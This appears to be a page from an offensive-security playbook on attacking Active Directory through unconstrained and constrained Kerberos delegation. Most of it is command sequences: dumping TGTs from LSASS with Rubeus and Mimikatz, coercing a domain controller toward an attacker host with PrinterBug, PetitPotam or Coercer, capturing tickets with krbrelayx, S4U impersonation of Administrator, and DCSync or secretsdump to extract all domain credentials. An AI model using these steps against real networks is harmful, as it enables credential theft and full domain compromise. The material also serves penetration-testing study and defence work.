# Unconstrained & Constrained Delegation

> Parent page: [Delegation Attacks](delegation.md)

## 3. Unconstrained Delegation

### 3.1 How It Works

```text
User authenticates to a server with unconstrained delegation
  → KDC issues a TGT; user sends the TGT with the forwardable flag
  → Server stores the user's TGT in LSASS memory
  → Server can use that TGT to access any other service as the user
  → TGTs accumulate as users authenticate to the server
```

Attacker view:

- Compromise the machine, dump LSASS, and find TGTs of users who authenticated recently.
- If a Domain Admin authenticated, you have a Domain Admin TGT.
- If no high-privilege user authenticated, coerce a Domain Controller to authenticate to the server (PrinterBug or PetitPotam). The DC sends its TGT. Use it to DCSync.
- Domain Controllers always have unconstrained delegation. Only non-DC machines are interesting.

### 3.2 Enumeration

```powershell
# PowerView (from a Windows foothold)
Get-DomainComputer -Unconstrained | select name, dnshostname, useraccountcontrol
Get-DomainUser -Unconstrained | select samaccountname

# ADSearch (Linux-friendly)
.\ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))"

# Filter out Domain Controllers
Get-DomainComputer -Unconstrained | Where-Object {$_.samaccountname -notlike "*DC*"}
```

```bash
# LDAP query from Linux
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))' \
  name dnshostname userAccountControl

# NetExec
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --trusted-for-delegation
```

```cypher
// BloodHound query
MATCH (c:Computer {unconstraineddelegation:true}) RETURN c.name
MATCH (u:User {unconstraineddelegation:true}) RETURN u.name
```

### 3.3 Attack Path 1: Dump Existing TGTs

```text
1. Compromise the server with unconstrained delegation (SYSTEM access needed).
2. Dump all Kerberos tickets from LSASS.
3. Find high-value TGTs (look for krbtgt, Administrator, Domain Admin accounts).
4. Import the TGT.
5. Access resources as the impersonated user.
```

```powershell
# Step 2: dump all tickets
.\Rubeus.exe dump /nowrap
.\Rubeus.exe dump /service:krbtgt /nowrap
```

```text
# Mimikatz
sekurlsa::tickets /export
sekurlsa::logonpasswords
```

```powershell
# Step 4: import the TGT
.\Rubeus.exe ptt /ticket:<BASE64_TICKET>

# Verify
klist
```

```text
# Mimikatz: import from an exported .kirbi file
kerberos::ptt C:\path\to\ticket.kirbi
```

```cmd
dir \\<DC_HOST>\C$
.\PsExec.exe \\<DC_HOST> cmd.exe
```

### 3.4 Attack Path 2: Coerce DC Authentication (PrinterBug / PetitPotam)

```text
Scenario: no high-privilege user authenticated yet.
  → Force the DC to authenticate to your server.
  → The DC sends its TGT.
  → You get the DC machine account TGT, then DCSync.
```

```powershell
# Step 1: on the compromised server, watch for new TGTs
.\Rubeus.exe monitor /interval:5 /nowrap
```

```bash
# Step 2: trigger coerced authentication from the DC to the compromised server

# Method A: PrinterBug (MS-RPRN, needs a domain user)
printerbug.py '<DOMAIN>/<USERNAME>:<PASSWORD>'@<DC_IP> <ATTACKER_IP>

# Method B: PetitPotam (MS-EFSRPC, sometimes works unauthenticated)
impacket-PetitPotam -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> <ATTACKER_IP> <DC_IP>
impacket-PetitPotam <ATTACKER_IP> <DC_IP>

# Method C: Coercer (tries all coercion methods)
Coercer coerce -t <DC_IP> -l <ATTACKER_IP> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN>
```

```powershell
# SpoolSample (Windows)
.\SpoolSample.exe <DC_IP> <ATTACKER_IP>
```

```text
# Step 3: catch the DC machine account TGT in the Rubeus monitor output
Look for: ServiceName: krbtgt | UserName: <DC_HOST>$ (DC machine account)
```

```powershell
# Step 4: import the DC machine account TGT
.\Rubeus.exe ptt /ticket:<DC_TGT_BASE64>
```

```text
# Step 5: DCSync as the DC machine account (Mimikatz)
lsadump::dcsync /user:krbtgt /domain:<DOMAIN>
lsadump::dcsync /all /csv
```

```bash
# Or with Impacket from Linux
impacket-getST -spn 'cifs/<DC_FQDN>' -impersonate 'Administrator' \
  -hashes :<NT_HASH> '<DOMAIN>/<DC_HOST>$'
impacket-secretsdump -k -no-pass <DC_FQDN>
```

### Unconstrained Delegation Attack from Linux

```bash
# Step 1: krbrelayx setup on the attacker machine
pip3 install krbrelayx
krbrelayx.py --krbsalt '<DOMAIN>.<USERNAME>' --krbpass '<MACHINE_PASSWORD>'
```

```bash
# Step 2: coerce (PrinterBug from Linux)
printerbug.py '<DOMAIN>/<USERNAME>:<PASSWORD>'@<DC_IP> <ATTACKER_IP>
```

```text
Step 3: krbrelayx catches the TGT and saves it as a .ccache file.
```

```bash
# Step 4: use the .ccache
export KRB5CCNAME=<TICKET_FILE>.ccache
impacket-secretsdump -k -no-pass -dc-ip <DC_IP> '<DOMAIN>/<DC_HOST>$'@<DC_IP>
```

---

## 4. Constrained Delegation

### 4.1 How It Works

```text
Admin configures: "WebServer can impersonate users only to mssql/<SQL_HOST>"
  → msDS-AllowedToDelegateTo = mssql/<SQL_HOST>
```

Attack flow (after the service account is compromised):

1. You have the account's hash or password.
2. S4U2Self: request a TGS for `Administrator` to the service itself. The KDC issues a forwardable TGS. No Administrator credentials are needed.
3. S4U2Proxy: use that TGS to get a TGS for `Administrator` to the target SPN.
4. Present the TGS to the target service and access it as `Administrator`.

Key points:

- You can impersonate any user (including Domain Admin) to the target service.
- Protected Users may block delegation. Disabled users sometimes still work.
- Protocol Transition mode does not need Kerberos auth from the victim first.
- You can reach only the SPNs in `msDS-AllowedToDelegateTo`.
- `cifs/<TARGET_HOST>` gives file system access. `host/<TARGET_HOST>` gives WMI and remote execution. `ldap/<DC_HOST>` allows DCSync.

### 4.2 Enumeration

```powershell
# PowerView
Get-DomainUser -TrustedToAuth | select samaccountname, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select name, msds-allowedtodelegateto

# Find accounts with Protocol Transition (TRUSTED_TO_AUTH_FOR_DELEGATION, 0x1000000)
Get-DomainUser | Where-Object {$_.useraccountcontrol -band 0x1000000}
```

```bash
# LDAP query
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(msDS-AllowedToDelegateTo=*)' \
  sAMAccountName msDS-AllowedToDelegateTo userAccountControl

# NetExec
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M find-delegation
```

```cypher
// BloodHound
MATCH (u:User) WHERE u.allowedtodelegate IS NOT NULL RETURN u.name, u.allowedtodelegate
MATCH (c:Computer) WHERE c.allowedtodelegate IS NOT NULL RETURN c.name, c.allowedtodelegate
```

Attack surface from `msDS-AllowedToDelegateTo`:

| SPN | Access |
|---|---|
| `cifs/<TARGET_HOST>` | Read/write file system, PsExec → SYSTEM |
| `http/<TARGET_HOST>` | Web service impersonation |
| `ldap/<DC_HOST>` | DCSync rights |
| `host/<TARGET_HOST>` | WMI execution |
| `mssql/<TARGET_HOST>` | Database access as any user |
| `krbtgt/<DOMAIN>` | Equivalent to a Golden Ticket |

### 4.3 Exploitation — Rubeus (Windows)

```powershell
# Step 1: get a TGT for the service account
# With password
.\Rubeus.exe asktgt /user:<SERVICE_ACCOUNT> /password:'<PASSWORD>' \
  /domain:<DOMAIN> /dc:<DC_IP> /nowrap

# With NTLM hash
.\Rubeus.exe asktgt /user:<SERVICE_ACCOUNT> /rc4:<NT_HASH> \
  /domain:<DOMAIN> /dc:<DC_IP> /nowrap

# Step 2: S4U attack — impersonate Administrator to cifs/<TARGET_HOST>
.\Rubeus.exe s4u /ticket:<TGT_BASE64> \
  /impersonateuser:Administrator \
  /msdsspn:cifs/<TARGET_FQDN> \
  /ptt

# Step 3: verify and access
klist
dir \\<TARGET_COMPUTER>\C$
```

```cmd
.\PsExec.exe \\<TARGET_COMPUTER> cmd.exe
```

```powershell
# Step 4 (optional): get host/ as well (alt service trick)
.\Rubeus.exe s4u /ticket:<TGT_BASE64> \
  /impersonateuser:Administrator \
  /msdsspn:cifs/<TARGET_FQDN> \
  /altservice:host \
  /ptt
```

The KDC validates the server part of the SPN, not the service. A delegation to `cifs/` can request `altservice:host` for free.

### 4.3 Exploitation — Impacket (Linux)

```bash
# With password
impacket-getST -spn 'cifs/<TARGET_FQDN>' \
  -impersonate 'Administrator' \
  '<DOMAIN>/<SERVICE_ACCOUNT>:<PASSWORD>' \
  -dc-ip <DC_IP>

# With hash
impacket-getST -spn 'cifs/<TARGET_FQDN>' \
  -impersonate 'Administrator' \
  -hashes :<NT_HASH> \
  '<DOMAIN>/<SERVICE_ACCOUNT>' \
  -dc-ip <DC_IP>
# Output: Administrator.ccache
```

```bash
export KRB5CCNAME=./Administrator.ccache

impacket-smbclient -k -no-pass '<DOMAIN>/Administrator@<TARGET_FQDN>'
impacket-secretsdump -k -no-pass <TARGET_FQDN>
impacket-psexec -k -no-pass <TARGET_FQDN>
```

### Delegation to ldap/<DC_HOST> → DCSync

```bash
impacket-getST -spn 'ldap/<DC_FQDN>' \
  -impersonate 'Administrator' \
  '<DOMAIN>/<SERVICE_ACCOUNT>:<PASSWORD>' \
  -dc-ip <DC_IP>

export KRB5CCNAME=./Administrator.ccache
impacket-secretsdump -k -no-pass -just-dc <DC_FQDN>
```

### Constrained Delegation with Protocol Transition

Protocol Transition means `TRUSTED_TO_AUTH_FOR_DELEGATION` is set. S4U2Self works with any authentication type, so no Kerberos auth is needed from the victim. The attack commands are the same; `impacket-getST` handles it.

```powershell
Get-DomainUser <SERVICE_ACCOUNT> | select useraccountcontrol
```

---

